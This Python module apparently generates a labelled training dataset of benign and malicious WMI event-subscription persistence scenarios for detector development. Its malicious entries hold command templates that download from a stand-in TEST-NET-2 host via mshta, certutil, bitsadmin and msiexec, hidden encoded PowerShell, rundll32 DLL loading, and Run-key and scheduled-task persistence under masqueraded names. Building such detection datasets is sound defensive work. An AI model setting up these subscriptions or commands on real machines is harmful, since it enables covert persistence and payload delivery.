"""Expanded catalogue: more families, triggers and hard negatives.

The original catalogue covers the core V1-V9 tradecraft. This module adds
controlled variations that exercise *different* detection surfaces without
turning the dataset into near-duplicates:

* benign operations using CommandLine/LogFile/SMTP/NTEventLog consumers;
* WQL triggers other than process creation (service modification, process
  deletion, WMI process start trace, registry changes);
* payload styles: rundll32, mshta, certutil, bitsadmin, wscript, msiexec,
  wmic/schtasks via cmd, encoded PowerShell, JScript network primitives;
* namespace and naming variations, including a second allow-list clone.

All payloads stay inert: they write a marker text or reference a TEST-NET-2
URL. The module only serialises data; nothing here is executed.
"""

from __future__ import annotations

from typing import Any

from .scenario_catalog import (
    ENCODED_PAYLOAD,
    SID_STUDENT,
    SID_SYSTEM,
    USER_STUDENT,
    USER_SYSTEM,
    make_scenario,
)

MARKER_PUBLIC = r"C:\Users\Public\nt230_d12_marker.txt"
MARKER_WINDOWS_TEMP = r"C:\Windows\Temp\nt230_d12_marker.txt"


def _timer(timer_id: str) -> str:
    return f"SELECT * FROM __TimerEvent WHERE TimerID = '{timer_id}'"


def _process_query(within: int = 5, name: str = "notepad.exe") -> str:
    return (
        f"SELECT * FROM __InstanceCreationEvent WITHIN {within} "
        "WHERE TargetInstance ISA 'Win32_Process' "
        f"AND TargetInstance.Name = '{name}'"
    )


def _benign(
    scenario_id: str,
    variant: str,
    description: str,
    tags: list[str],
    *,
    filter_name: str,
    query: str,
    consumer_name: str,
    consumer_class: str,
    consumer_properties: dict[str, str],
    event_namespace: str = "root\\cimv2",
    filter_namespace: str = "root\\subscription",
    consumer_namespace: str | None = None,
    processes: list[dict[str, Any]] | None = None,
) -> dict[str, Any]:
    return make_scenario(
        scenario_id=scenario_id,
        label=0,
        category="benign",
        variant=variant,
        description=description,
        tags=tags,
        filter_name=filter_name,
        query=query,
        consumer_name=consumer_name,
        consumer_class=consumer_class,
        consumer_properties=consumer_properties,
        event_namespace=event_namespace,
        filter_namespace=filter_namespace,
        consumer_namespace=consumer_namespace,
        creator_sid=SID_SYSTEM,
        creator_user=USER_SYSTEM,
        processes=processes,
    )


def _malicious(
    scenario_id: str,
    variant: str,
    description: str,
    tags: list[str],
    *,
    filter_name: str,
    query: str,
    consumer_name: str,
    consumer_class: str,
    consumer_properties: dict[str, str],
    event_namespace: str = "root\\cimv2",
    filter_namespace: str = "root\\subscription",
    consumer_namespace: str | None = None,
    processes: list[dict[str, Any]] | None = None,
) -> dict[str, Any]:
    return make_scenario(
        scenario_id=scenario_id,
        label=1,
        category="malicious",
        variant=variant,
        description=description,
        tags=tags,
        filter_name=filter_name,
        query=query,
        consumer_name=consumer_name,
        consumer_class=consumer_class,
        consumer_properties=consumer_properties,
        event_namespace=event_namespace,
        filter_namespace=filter_namespace,
        consumer_namespace=consumer_namespace,
        creator_sid=SID_STUDENT,
        creator_user=USER_STUDENT,
        processes=processes,
    )


def build_expanded_scenarios() -> list[dict[str, Any]]:
    scenarios: list[dict[str, Any]] = []

    # ------------------------------------------------------------------ B7
    scenarios.append(
        _benign(
            "B7_endpoint_inventory",
            "B7",
            "Approved inventory: LogFileEventConsumer records computer-system changes.",
            ["hard-negative", "inventory"],
            filter_name="Endpoint Inventory",
            query="SELECT * FROM __InstanceModificationEvent WITHIN 300 "
            "WHERE TargetInstance ISA 'Win32_ComputerSystem'",
            consumer_name="Endpoint Inventory Log",
            consumer_class="LogFileEventConsumer",
            consumer_properties={"LogFilePath": r"C:\ProgramData\Inventory\computer.log"},
        )
    )

    # ------------------------------------------------------------------ B8
    scenarios.append(
        _benign(
            "B8_patch_compliance",
            "B8",
            "Approved patch compliance job: wusa.exe runs quietly on a timer.",
            ["hard-negative", "commandline-consumer", "patching"],
            filter_name="Patch Compliance Check",
            query=_timer("PatchComplianceTimer"),
            consumer_name="Patch Compliance Action",
            consumer_class="CommandLineEventConsumer",
            consumer_properties={"CommandLineTemplate": "wusa.exe /quiet /norestart"},
            event_namespace="root\\default",
        )
    )

    # ------------------------------------------------------------------ B9
    scenarios.append(
        _benign(
            "B9_process_audit",
            "B9",
            "Approved process audit: LogFileEventConsumer records new processes.",
            ["hard-negative", "process-audit"],
            filter_name="Process Audit Filter",
            query=_process_query(within=600, name="explorer.exe"),
            consumer_name="Process Audit Log",
            consumer_class="LogFileEventConsumer",
            consumer_properties={"LogFilePath": r"C:\ProgramData\Audit\process.log"},
        )
    )

    # ------------------------------------------------------------------ B10
    scenarios.append(
        _benign(
            "B10_disk_capacity_smtp",
            "B10",
            "Approved capacity alert: SMTPEventConsumer warns on low disk space.",
            ["hard-negative", "smtp-consumer", "capacity"],
            filter_name="Disk Capacity Alert",
            query="SELECT * FROM __InstanceModificationEvent WITHIN 900 "
            "WHERE TargetInstance ISA 'Win32_LogicalDisk'",
            consumer_name="Disk Capacity Mailer",
            consumer_class="SMTPEventConsumer",
            consumer_properties={
                "Subject": "Disk space warning on NT230-LAB",
                "Message": "Free space is below the operations threshold.",
                "ToLine": "ops@example.invalid",
            },
        )
    )

    # ------------------------------------------------------------------ B11
    scenarios.append(
        _benign(
            "B11_gpo_refresh",
            "B11",
            "Approved policy refresh: gpupdate.exe runs on a timer.",
            ["hard-negative", "commandline-consumer", "group-policy"],
            filter_name="GPO Refresh Trigger",
            query=_timer("GpoRefreshTimer"),
            consumer_name="GPO Refresh Action",
            consumer_class="CommandLineEventConsumer",
            consumer_properties={"CommandLineTemplate": "gpupdate.exe /force"},
            event_namespace="root\\default",
        )
    )

    # ------------------------------------------------------------------ B12
    scenarios.append(
        _benign(
            "B12_disk_inventory_namespace",
            "B12",
            "Approved disk inventory in root\\Inventory; namespace is not malicious by itself.",
            ["hard-negative", "custom-namespace", "inventory"],
            filter_name="Disk Inventory",
            query="SELECT * FROM __InstanceModificationEvent WITHIN 900 "
            "WHERE TargetInstance ISA 'Win32_LogicalDisk'",
            consumer_name="Disk Inventory Log",
            consumer_class="LogFileEventConsumer",
            consumer_properties={"LogFilePath": r"C:\ProgramData\Inventory\disk.log"},
            filter_namespace="root\\Inventory",
        )
    )

    # ------------------------------------------------------------------ B13
    scenarios.append(
        _benign(
            "B13_av_service_audit",
            "B13",
            "Approved antivirus service audit through NTEventLogEventConsumer.",
            ["hard-negative", "eventlog-consumer", "security-ops"],
            filter_name="AV Service Audit",
            query="SELECT * FROM __InstanceModificationEvent WITHIN 60 "
            "WHERE TargetInstance ISA 'Win32_Service'",
            consumer_name="AV Service Audit Writer",
            consumer_class="NTEventLogEventConsumer",
            consumer_properties={"SourceName": "NT230 AV Audit", "EventType": "1", "Category": "0"},
        )
    )

    # ------------------------------------------------------------------ B14
    scenarios.append(
        _benign(
            "B14_backup_job",
            "B14",
            "Approved backup job: robocopy writes to a fixed backup volume.",
            ["hard-negative", "commandline-consumer", "backup"],
            filter_name="Nightly Backup Job",
            query=_timer("NightlyBackupJobTimer"),
            consumer_name="Nightly Backup Action",
            consumer_class="CommandLineEventConsumer",
            consumer_properties={
                "CommandLineTemplate": (
                    r'robocopy.exe "D:\Data" "E:\Backup" /MIR /R:1 /W:5 '
                    r'/LOG:C:\ProgramData\Backup\backup.log'
                )
            },
            event_namespace="root\\default",
        )
    )

    # ------------------------------------------------------------------ B15
    scenarios.append(
        _benign(
            "B15_helpdesk_inventory",
            "B15",
            "Approved helpdesk inventory: systeminfo output is collected on a timer.",
            ["hard-negative", "commandline-consumer", "inventory"],
            filter_name="Helpdesk Inventory Trigger",
            query=_timer("HelpdeskInventoryTimer"),
            consumer_name="Helpdesk Inventory Action",
            consumer_class="CommandLineEventConsumer",
            consumer_properties={
                "CommandLineTemplate": (
                    r"systeminfo.exe > C:\ProgramData\Helpdesk\sysinfo.txt"
                )
            },
            event_namespace="root\\default",
        )
    )

    # ------------------------------------------------------------------ B16
    scenarios.append(
        _benign(
            "B16_ops_disk_heartbeat",
            "B16",
            "Approved operations heartbeat in a custom namespace; no sensitive WQL target.",
            ["hard-negative", "custom-namespace", "operations"],
            filter_name="Ops Disk Heartbeat",
            query="SELECT * FROM __InstanceModificationEvent WITHIN 600 "
            "WHERE TargetInstance ISA 'Win32_LogicalDisk'",
            consumer_name="Ops Disk Log",
            consumer_class="LogFileEventConsumer",
            consumer_properties={"LogFilePath": r"C:\ProgramData\Ops\disk.log"},
            filter_namespace="root\\OpsMonitoring",
        )
    )

    # ------------------------------------------------------------------ M10
    scenarios.append(
        _malicious(
            "M10_timer_rundll32",
            "V10",
            "V10 payload variation: timer triggers rundll32 with a user-writable DLL path.",
            ["V10", "timer", "rundll32"],
            filter_name="Cache Sync",
            query=_timer("CacheSyncTimer"),
            consumer_name="Cache Sync Action",
            consumer_class="CommandLineEventConsumer",
            consumer_properties={
                "CommandLineTemplate": r"rundll32.exe C:\Users\Public\cache.dll,Run"
            },
            event_namespace="root\\default",
            processes=[
                {
                    "UtcTime": "2026-11-17T09:10:00Z",
                    "Image": r"C:\Windows\System32\rundll32.exe",
                    "ParentImage": r"C:\Windows\System32\wbem\WmiPrvSE.exe",
                    "CommandLine": r"rundll32.exe C:\Users\Public\cache.dll,Run",
                    "User": USER_STUDENT,
                }
            ],
        )
    )

    # ------------------------------------------------------------------ M11
    scenarios.append(
        _malicious(
            "M11_process_mshta",
            "V11",
            "V11 command-line variation: process trigger launches mshta with an inert URL.",
            ["V11", "process-wql", "mshta", "network"],
            filter_name="Update Helper",
            query=_process_query(within=5, name="notepad.exe"),
            consumer_name="Update Helper Action",
            consumer_class="CommandLineEventConsumer",
            consumer_properties={
                "CommandLineTemplate": "mshta.exe http://198.51.100.23/a.hta"
            },
        )
    )

    # ------------------------------------------------------------------ M12
    scenarios.append(
        _malicious(
            "M12_service_activescript",
            "V12",
            "V12 trigger variation: service modification fires an inline VBScript writer.",
            ["V12", "service-wql", "activescript"],
            filter_name="Service State Sync",
            query="SELECT * FROM __InstanceModificationEvent WITHIN 5 "
            "WHERE TargetInstance ISA 'Win32_Service'",
            consumer_name="Service State Action",
            consumer_class="ActiveScriptEventConsumer",
            consumer_properties={
                "ScriptingEngine": "VBScript",
                "ScriptText": (
                    'Set fso = CreateObject("Scripting.FileSystemObject")\r\n'
                    f'Set f = fso.CreateTextFile("{MARKER_WINDOWS_TEMP}", True)\r\n'
                    'f.WriteLine "NT230-D12-MARKER"\r\n'
                    "f.Close\r\n"
                ),
            },
        )
    )

    # ------------------------------------------------------------------ M13
    scenarios.append(
        _malicious(
            "M13_process_stop_certutil",
            "V13",
            "V13 trigger variation: process deletion launches certutil with a TEST-NET-2 URL.",
            ["V13", "process-deletion", "certutil", "network"],
            filter_name="Cleanup Task",
            query="SELECT * FROM __InstanceDeletionEvent WITHIN 30 "
            "WHERE TargetInstance ISA 'Win32_Process'",
            consumer_name="Cleanup Action",
            consumer_class="CommandLineEventConsumer",
            consumer_properties={
                "CommandLineTemplate": (
                    r"certutil.exe -urlcache -f http://198.51.100.23/x %TEMP%\x"
                )
            },
            processes=[
                {
                    "UtcTime": "2026-11-17T09:13:00Z",
                    "Image": r"C:\Windows\System32\certutil.exe",
                    "ParentImage": r"C:\Windows\System32\wbem\WmiPrvSE.exe",
                    "CommandLine": r"certutil.exe -urlcache -f http://198.51.100.23/x %TEMP%\x",
                    "User": USER_STUDENT,
                }
            ],
        )
    )

    # ------------------------------------------------------------------ M14
    scenarios.append(
        _malicious(
            "M14_process_trace_encoded",
            "V14",
            "V14 trigger variation: Win32_ProcessStartTrace plus encoded PowerShell.",
            ["V14", "process-trace", "encoded"],
            filter_name="Trace Sync",
            query="SELECT * FROM Win32_ProcessStartTrace",
            consumer_name="Trace Sync Action",
            consumer_class="CommandLineEventConsumer",
            consumer_properties={
                "CommandLineTemplate": (
                    "powershell.exe -NoProfile -WindowStyle Hidden "
                    f"-EncodedCommand {ENCODED_PAYLOAD}"
                )
            },
        )
    )

    # ------------------------------------------------------------------ M15
    scenarios.append(
        _malicious(
            "M15_custom_namespace_timer",
            "V15",
            "V15 namespace/name variation: custom namespace, masqueraded name and a copy payload.",
            ["V15", "custom-namespace", "masquerade", "timer"],
            filter_name="Windows Defender Cache",
            query=_timer("DefenderCacheTimer"),
            consumer_name="Defender Cache Action",
            consumer_class="CommandLineEventConsumer",
            consumer_properties={
                "CommandLineTemplate": (
                    r'cmd.exe /c copy /y "%APPDATA%\cache.dat" "%TEMP%\cache.dat"'
                )
            },
            event_namespace="root\\default",
            filter_namespace="root\\HiddenOps",
        )
    )

    # ------------------------------------------------------------------ M16
    scenarios.append(
        _malicious(
            "M16_timer_bitsadmin",
            "V16",
            "V16 transfer variation: bitsadmin downloads from a TEST-NET-2 address.",
            ["V16", "timer", "bitsadmin", "network"],
            filter_name="Delivery Task",
            query=_timer("DeliveryTaskTimer"),
            consumer_name="Delivery Action",
            consumer_class="CommandLineEventConsumer",
            consumer_properties={
                "CommandLineTemplate": (
                    r"bitsadmin.exe /transfer job http://198.51.100.23/x %TEMP%\x"
                )
            },
            event_namespace="root\\default",
        )
    )

    # ------------------------------------------------------------------ M17
    scenarios.append(
        _malicious(
            "M17_custom_namespace_script",
            "V17",
            "V17 combination: custom namespace, process trigger and JScript network primitive.",
            ["V17", "custom-namespace", "activescript", "network"],
            filter_name="Telemetry Sync",
            query=_process_query(within=10, name="svchost.exe"),
            consumer_name="Telemetry Sync Action",
            consumer_class="ActiveScriptEventConsumer",
            consumer_properties={
                "ScriptingEngine": "JScript",
                "ScriptText": (
                    'var sh = new ActiveXObject("WScript.Shell");\r\n'
                    'var http = new ActiveXObject("MSXML2.XMLHTTP");\r\n'
                    'http.open("GET", "http://198.51.100.23/collect", false);\r\n'
                    f'sh.Run("cmd /c echo NT230-D12-MARKER > \\"{MARKER_WINDOWS_TEMP}\\"", 0, false);\r\n'
                ),
            },
            filter_namespace="root\\HiddenOps",
        )
    )

    # ------------------------------------------------------------------ M18
    scenarios.append(
        _malicious(
            "M18_allowlist_clone_encoded",
            "V18",
            "V18 allow-list clone: built-in names, encoded PowerShell and a process trigger.",
            ["V18", "allowlist-bypass", "masquerade", "encoded"],
            filter_name="SCM Event Log Filter",
            query=_process_query(within=5, name="cmd.exe"),
            consumer_name="SCM Event Log Consumer",
            consumer_class="CommandLineEventConsumer",
            consumer_properties={
                "CommandLineTemplate": (
                    "powershell.exe -NoProfile -EncodedCommand " + ENCODED_PAYLOAD
                )
            },
        )
    )

    # ------------------------------------------------------------------ M19
    scenarios.append(
        _malicious(
            "M19_timer_wscript",
            "V19",
            "V19 script-host variation: timer launches wscript on a user-writable script.",
            ["V19", "timer", "wscript"],
            filter_name="Logon Script",
            query=_timer("LogonScriptTimer"),
            consumer_name="Logon Script Action",
            consumer_class="CommandLineEventConsumer",
            consumer_properties={
                "CommandLineTemplate": r"wscript.exe C:\Users\Public\sync.vbs"
            },
            event_namespace="root\\default",
        )
    )

    # ------------------------------------------------------------------ M20
    scenarios.append(
        _malicious(
            "M20_process_registry_write",
            "V20",
            "V20 command variation: cmd writes a Run-key value after a process trigger.",
            ["V20", "process-wql", "registry", "cmd"],
            filter_name="Run Key Guard",
            query=_process_query(within=10, name="explorer.exe"),
            consumer_name="Run Key Action",
            consumer_class="CommandLineEventConsumer",
            consumer_properties={
                "CommandLineTemplate": (
                    r'cmd.exe /c reg add HKCU\Software\NT230Lab /v Run '
                    r'/d "C:\Users\Public\cache.dll" /f'
                )
            },
        )
    )

    # ------------------------------------------------------------------ M21
    scenarios.append(
        _malicious(
            "M21_timer_msiexec",
            "V21",
            "V21 installer variation: msiexec retrieves a package from TEST-NET-2.",
            ["V21", "timer", "msiexec", "network"],
            filter_name="Update Worker",
            query=_timer("UpdateWorkerTimer"),
            consumer_name="Update Worker Action",
            consumer_class="CommandLineEventConsumer",
            consumer_properties={
                "CommandLineTemplate": "msiexec.exe /q /i http://198.51.100.23/x.msi"
            },
            event_namespace="root\\default",
        )
    )

    # ------------------------------------------------------------------ M22
    scenarios.append(
        _malicious(
            "M22_process_rundll32",
            "V22",
            "V22 process variant: process trigger launches rundll32 from a user path.",
            ["V22", "process-wql", "rundll32"],
            filter_name="Session Host",
            query=_process_query(within=5, name="notepad.exe"),
            consumer_name="Session Host Action",
            consumer_class="CommandLineEventConsumer",
            consumer_properties={
                "CommandLineTemplate": r"rundll32.exe C:\Users\Public\cache.dll,Start"
            },
        )
    )

    # ------------------------------------------------------------------ M23
    scenarios.append(
        _malicious(
            "M23_timer_schtasks",
            "V23",
            "V23 command variation: cmd creates a scheduled task from a timer payload.",
            ["V23", "timer", "schtasks", "cmd"],
            filter_name="Task Sync",
            query=_timer("TaskSyncTimer"),
            consumer_name="Task Sync Action",
            consumer_class="CommandLineEventConsumer",
            consumer_properties={
                "CommandLineTemplate": (
                    r'cmd.exe /c schtasks /create /tn NT230Sync '
                    r'/tr "cmd /c echo NT230-D12-MARKER > %TEMP%\nt230_sync.txt" '
                    "/sc onlogon /f"
                )
            },
            event_namespace="root\\default",
        )
    )

    # ------------------------------------------------------------------ M24
    scenarios.append(
        _malicious(
            "M24_activescript_wscript_shell",
            "V24",
            "V24 ActiveScript variation: WScript.Shell launches a marker command invisibly.",
            ["V24", "process-wql", "activescript"],
            filter_name="Script Action",
            query=_process_query(within=5, name="notepad.exe"),
            consumer_name="Script Action Consumer",
            consumer_class="ActiveScriptEventConsumer",
            consumer_properties={
                "ScriptingEngine": "VBScript",
                "ScriptText": (
                    'Set sh = CreateObject("WScript.Shell")\r\n'
                    f'sh.Run "cmd.exe /c echo NT230-D12-MARKER > ""{MARKER_PUBLIC}""", 0, False\r\n'
                ),
            },
        )
    )

    return scenarios
